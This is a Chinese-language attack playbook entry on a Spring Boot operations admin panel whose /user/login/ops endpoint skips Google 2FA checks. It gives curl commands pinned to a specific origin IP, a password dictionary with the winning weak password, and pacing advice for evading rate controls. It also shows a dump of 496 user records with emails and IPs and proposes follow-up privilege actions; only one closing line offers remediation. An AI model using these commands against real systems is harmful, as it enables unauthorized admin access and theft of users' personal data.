# Spring Boot OPS 后台 /api/core/v1/user/login/ops：弱口令 + 服务端不校验 Google 2FA → 直接签发管理员 JWT

> 同主机的匿名「账号存在性 / 2FA 绑定状态」oracle 见 KB 707（/api/core/v1/user/public/check_google_secret），两条配合使用：707 负责筛账号+判 2FA，本条负责真正拿会话。

## 0. 前置条件

- 目标为 Spring Boot 后台，接口前缀 `/api/core/v1`，统一响应 `{"code","errorMsg","data"}`；前端是 umi/antd-admin SPA（bundle 形如 `/umi.<hash>.js`，2MB 级），前面通常挂 nginx（本例 nginx 1.28.2）+ WAF。
- 登录页有独立的「运维 / OPS」入口，契约（可从 bundle 里 grep `login/ops` 或 `userKind` 确认）：
  `POST /api/core/v1/user/login/ops`，body `{loginName, loginPwd, clientType:"web", userKind:"OPS"}`。
- **缺陷本质**：该接口只比对 `loginName` + `loginPwd`，不读取 `googleSecret` / `googleCode` 任何字段，也不看账号的 `needGoogleSecretFlag`，口令正确即签发 JWT。
- 通道必须钉真实后台 vhost：`Host/SNI = sys.<brand>-admin.com`，用 `--resolve` 指向源站 IP。错 Host 或裸 IP 只会落 WAF 404 页。
- 本机有 TUN / fake-IP / 全局代理时，curl 必须 `--noproxy '*'`，并先做负控（`192.0.2.123:443` 应超时）再下任何结论。

## 1. 基线 + 负控

```bash
VHOST=sys.<brand>-admin.com
IP=<真实 A 记录 IP>        # 本例 18.163.130.179

# 负控（必须超时，否则本机代理在伪造响应）
curl -sk --noproxy '*' --resolve 192.0.2.123:443:192.0.2.123 \
  --connect-timeout 5 "https://192.0.2.123/" -o /dev/null \
  -w 'neg code=%{http_code} size=%{size_download}\n'

# 正控：应拿到后台 SPA 首页
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" "https://$VHOST/" \
  -o base.html -w 'code=%{http_code} size=%{size_download}\n'
# 本例：200 / 6293B / md5 68df911b8bbb...
```

判据：正控 200 且大小稳定（本例 6293B）。若返回几百字节的 WAF 拦截页 → Host/SNI 不对或域名解析到 CDN。

## 2. 先确认该账号已开 Google 2FA（为“绕过”提供对照）

```bash
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" \
  -X POST "https://$VHOST/api/core/v1/user/public/check_google_secret" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '{"loginName":"admin"}'
```

```json
{"code":"200","errorMsg":"SUCCESS","data":{"userGoogleSecretFlag":"1","needGoogleSecretFlag":"1"}}
```

- `userGoogleSecretFlag=1`：已绑定 Google Authenticator。
- `needGoogleSecretFlag=1`：登录流程**要求**输入动态码。
- 记下这个值。第 3 步请求体里不带任何动态码却成功，2FA 绕过才成立；没有这一步就是“可能本来就没开 2FA”，结论会被质疑。

## 3. 主利用点：/user/login/ops 弱口令 + 免动态码签发 JWT

```http
POST /api/core/v1/user/login/ops HTTP/1.1
Host: sys.<brand>-admin.com
Content-Type: application/json

{"loginName":"admin","loginPwd":"888888","clientType":"web","userKind":"OPS"}
```

```json
{"code":"200","errorMsg":"SUCCESS","data":{
  "token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDAwMDAwMDAwMDAwMDAwMDAiLCJleHAiOjE3OTQ0MDYxMjN9.<REDACTED_SIGNATURE>",
  "expireTime":1794406123858,
  "userId":"100000000000000000"
}}
```

- 成功判据：`code="200"` + `data.token` 存在。`expireTime` 为毫秒时间戳（本例 exp≈2026-11-11，有效期数天）。
- 请求体**不要**带 `googleSecret`/`googleCode`；带上反而可能因为服务端拿到空值走另一分支。
- 口令错误时返回 `AUTH00001`（无 `data.token`），与成功响应结构可区分。

## 4. token 回验（注意：裸 token，不是 Bearer）

```http
POST /api/core/v1/user/permission_none/my HTTP/1.1
Host: sys.<brand>-admin.com
Authorization: <上一步拿到的裸 JWT>
client: sys
language: zh-CN
Content-Type: application/json

{}
```

```json
{"code":"200","data":{"id":"100000000000000000","kind":"OPS",
 "loginName":"admin","nickname":"运维中心管理员","status":"normal"}}
```

- **本族 token 直接放 `Authorization` 头，不加 `Bearer ` 前缀**；加了会被判 token 错误。
- `kind:"OPS"` 即运维管理员身份，是“拿到后台权限”的直接证据。

## 5. 权限边界（别把 300003 当成失败）

```bash
# 数据面：全量用户
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" \
  -X POST "https://$VHOST/api/core/v1/user/list" \
  -H "Authorization: $TOKEN" -H 'Content-Type: application/json' \
  --data-binary '{"pageIndex":1,"pageSize":10}'
# 本例：200 / 321,618B / 496 条用户（id/kind/loginName/email/registerIp/... ）

# 管理面：actuator 仍被功能权限挡住
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" \
  -H "Authorization: $TOKEN" "https://$VHOST/api/actuator/env"
# 200 {"code":"300","errorCode":"300003","errorMsg":"访问/操作权限不足"}
```

对照意义：
| 请求 | 返回 | 含义 |
|---|---|---|
| 无 token 访问 actuator | `300 / errorCode=300000 / token错误` | 请求未认证 |
| 带 token 访问 actuator | `300 / errorCode=300003 / 访问/操作权限不足` | **token 已认证**，只是该账号缺功能权限 |

报告里必须写清这层区别：token 有效 ≠ 全功能，OPS 账号能读业务数据但不一定能打 actuator / 系统配置。

## 6. 口令节奏与字典（实测）

- 单账号 `admin` 跑了 28 组小字典：前 19 组全部 `AUTH00001`
  （qwe12345 / qwe123 / qwe1234 / qwer123 / zxc123 / asd123 / admin123 / Admin@123 / P@ssw0rd …），
  **第 20 组 `888888` 命中**。
- 全程 **无 429、无账号锁定、无验证码**；建议 3~4s/发、每发新建连接，避免触发按 IP 的通用风控。
- 优先顺序建议：`888888` / `123456` / `admin123` / `Aa123456` / `admin@123` / `qwe123` —— 内建运维账号在本族里 888888 的命中率明显偏高。

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| 404 / 几百字节拦截页 | Host/SNI 未钉真实 vhost，或域名解析到 CDN/WAF |
| 本地 200 但内容杂乱、md5 每次都变 | TUN / fake-IP 假响应，加 `--noproxy '*'` + 负控 |
| `AUTH00001` | 口令错（继续字典）；若所有口令都 AUTH00001 且账号确实存在，注意大小写/前后空格 |
| `code=300 / 300000 token错误` 出现在回验 | Authorization 头前缀错了（**不要** Bearer），或 token 被截断/带引号 |
| login/ops 返回参数校验错误 | body 缺 `clientType`/`userKind`，或字段名不是 `loginPwd`（回前端 bundle 找真实字段） |
| check_google_secret 显示 needGoogleSecretFlag=0 | 该账号本就没开 2FA，此时是纯弱口令，不构成“2FA 绕过”，报告要分开写 |
| 带 token 打 actuator 得 300003 | 正常。该账号只有业务数据权限，不是 token 无效 |

## 8. 影响与后续

- 直接后果：零凭据拿到 OPS 运维管理员会话，可读全量用户档案（本例 496 条，含 email / registerIp）。
- 后续可探：同一 token 打 `/api/core/v1/user/*` 其余接口（改密、改角色、绑/解绑 2FA）、站点配置类接口；注意 300003 是账号级功能权限，换更高级别账号（kind=ADMIN/SYSTEM）才可能突破。
- 修复视角（写报告用）：`login/ops` 必须校验 `googleSecret` 且与 `needGoogleSecretFlag` 联动；内置管理员口令必须强制改；登录接口加账号级失败计数与验证码。